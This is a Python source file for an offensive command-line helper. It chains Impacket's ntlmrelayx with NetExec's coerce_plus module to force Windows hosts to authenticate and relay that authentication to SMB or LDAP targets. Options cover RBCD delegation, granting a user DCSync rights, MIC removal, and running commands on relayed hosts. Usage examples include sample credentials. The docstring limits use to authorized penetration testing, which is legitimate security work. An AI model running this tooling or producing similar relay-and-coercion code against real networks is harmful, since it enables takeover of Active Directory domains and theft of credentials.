"""napExec coercion -> relay helper.

Stands up Impacket's ntlmrelayx and then triggers authentication coercion with
NetExec's `coerce_plus` module so the coerced auth lands on your relay.

This is ACTIVE exploitation, not detection. It will attempt to relay captured
authentication. Only run it against systems you are explicitly authorized to
test, and make sure your relay targets and listener are in scope.

Usage examples
--------------
# SMB relay to a signing-disabled host, coerce the DC via PetitPotam-style methods
napexec-relay -l 10.10.14.7 --relay-targets relay_targets.txt \
    --coerce-target 10.10.10.5 -u jdoe -p 'Winter2025!' -d corp.local

# Relay to LDAP(S) for RBCD, then coerce a target server
napexec-relay -l 10.10.14.7 --relay-mode ldap --ldap-target ldaps://dc01.corp.local \
    --delegate-access --coerce-target 10.10.10.20 -u jdoe -p 'Winter2025!' -d corp.local

Always preview first with --dry-run.
"""

from __future__ import annotations

import argparse
import shutil
import signal
import subprocess
import sys
import time

from . import __version__
from .models import Credential

BANNER = f"napExec relay helper v{__version__} — ntlmrelayx + coerce_plus"


def build_relay_command(args) -> list[str]:
    cmd = [args.ntlmrelayx_path]
    if args.relay_targets:
        cmd += ["-tf", args.relay_targets]
    elif args.relay_target:
        cmd += ["-t", args.relay_target]
    elif args.relay_mode == "ldap" and args.ldap_target:
        cmd += ["-t", args.ldap_target]

    cmd += ["-smb2support"]

    if args.relay_mode == "ldap":
        if args.delegate_access:
            cmd += ["--delegate-access"]
        if args.escalate_user:
            cmd += ["--escalate-user", args.escalate_user]
        if args.remove_mic:
            cmd += ["--remove-mic"]
    else:  # smb relay
        if args.socks:
            cmd += ["-socks"]
        elif args.interactive:
            cmd += ["-i"]
        if args.command:
            cmd += ["-c", args.command]

    cmd += args.relay_extra
    return cmd


def build_coerce_command(args) -> list[str]:
    cred = Credential(
        args.username,
        args.hashes or args.password,
        "hash" if args.hashes else "password",
        args.domain,
        args.local_auth,
    )
    cmd = [args.nxc_path, "smb", args.coerce_target]
    if args.username:
        cmd += cred.nxc_flags()
    opts = [f"LISTENER={args.listener}"]
    if args.method:
        opts.append(f"METHOD={args.method}")
    cmd += ["-M", "coerce_plus", "-o", *opts]
    return cmd


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="napexec-relay",
        description="Stand up ntlmrelayx and trigger coercion (coerce_plus) toward it.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="ACTIVE exploitation — authorized testing only. Preview with --dry-run.",
    )
    p.add_argument("--version", action="version", version=f"napExec {__version__}")

    r = p.add_argument_group("relay")
    r.add_argument("-l", "--listener", required=True,
                   help="attacker IP that ntlmrelayx listens on / coercion points at")
    r.add_argument("--relay-mode", choices=["smb", "ldap"], default="smb",
                   help="relay protocol (default: smb)")
    g = r.add_mutually_exclusive_group()
    g.add_argument("--relay-target", help="single relay target (ntlmrelayx -t)")
    g.add_argument("--relay-targets", help="relay targets file (ntlmrelayx -tf)")
    r.add_argument("--ldap-target", help="LDAP target for ldap mode, e.g. ldaps://dc01.corp.local")
    r.add_argument("--delegate-access", action="store_true",
                   help="ldap mode: configure RBCD on relay (ntlmrelayx --delegate-access)")
    r.add_argument("--escalate-user", help="ldap mode: grant this user DCSync (--escalate-user)")
    r.add_argument("--remove-mic", action="store_true", help="ldap mode: --remove-mic")
    r.add_argument("-i", "--interactive", action="store_true", help="smb mode: -i interactive sessions")
    r.add_argument("--socks", action="store_true", help="smb mode: -socks (keep sessions)")
    r.add_argument("-c", "--command", help="smb mode: command to run on relay (-c)")
    r.add_argument("--relay-extra", nargs=argparse.REMAINDER, default=[],
                   help="extra args passed through to ntlmrelayx (put last)")

    c = p.add_argument_group("coercion")
    c.add_argument("--coerce-target", required=True, help="host to coerce authentication from")
    c.add_argument("-u", "--username", default="", help="username for authenticated coercion")
    c.add_argument("-p", "--password", default="", help="password")
    c.add_argument("-H", "--hashes", default="", help="NT hash (PtH)")
    c.add_argument("-d", "--domain", default="", help="domain")
    c.add_argument("--local-auth", action="store_true")
    c.add_argument("--method", help="coerce_plus METHOD (e.g. PetitPotam, PrinterBug, DFSCoerce)")

    e = p.add_argument_group("execution")
    e.add_argument("--ntlmrelayx-path", default="ntlmrelayx.py", help="path to ntlmrelayx.py")
    e.add_argument("--nxc-path", default="nxc", help="path to the nxc binary")
    e.add_argument("--delay", type=float, default=4.0,
                   help="seconds to let ntlmrelayx start before coercing (default 4)")
    e.add_argument("--coerce-repeat", type=int, default=1,
                   help="how many times to fire the coercion trigger")
    e.add_argument("--dry-run", action="store_true", help="print commands, do not execute")
    return p


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    print(BANNER, file=sys.stderr)

    if args.relay_mode == "smb" and not (args.relay_target or args.relay_targets):
        raise SystemExit("smb relay mode needs --relay-target or --relay-targets")
    if args.relay_mode == "ldap" and not args.ldap_target:
        raise SystemExit("ldap relay mode needs --ldap-target")

    relay_cmd = build_relay_command(args)
    coerce_cmd = build_coerce_command(args)

    print("[*] ntlmrelayx:  " + " ".join(relay_cmd), file=sys.stderr)
    print("[*] coercion:    " + " ".join(coerce_cmd), file=sys.stderr)

    if args.dry_run:
        print("[*] dry-run: nothing executed.", file=sys.stderr)
        return 0

    if shutil.which(args.ntlmrelayx_path) is None and "/" not in args.ntlmrelayx_path:
        raise SystemExit(f"ntlmrelayx not found: {args.ntlmrelayx_path} (install Impacket)")
    if shutil.which(args.nxc_path) is None and "/" not in args.nxc_path:
        raise SystemExit(f"nxc not found: {args.nxc_path}")

    print("\n[!] ACTIVE relay+coercion. Confirm your targets are in scope.\n", file=sys.stderr)

    relay_proc = subprocess.Popen(relay_cmd)
    try:
        print(f"[*] waiting {args.delay}s for ntlmrelayx to initialize...", file=sys.stderr)
        time.sleep(args.delay)
        for i in range(args.coerce_repeat):
            print(f"[*] firing coercion ({i + 1}/{args.coerce_repeat})...", file=sys.stderr)
            subprocess.run(coerce_cmd)
            if i + 1 < args.coerce_repeat:
                time.sleep(2)
        print("\n[*] Coercion sent. ntlmrelayx is still running — watch it for relayed "
              "auth. Press Ctrl-C to stop.\n", file=sys.stderr)
        relay_proc.wait()
    except KeyboardInterrupt:
        print("\n[*] stopping ntlmrelayx...", file=sys.stderr)
    finally:
        if relay_proc.poll() is None:
            relay_proc.send_signal(signal.SIGINT)
            try:
                relay_proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                relay_proc.kill()
    return 0


if __name__ == "__main__":
    sys.exit(main())
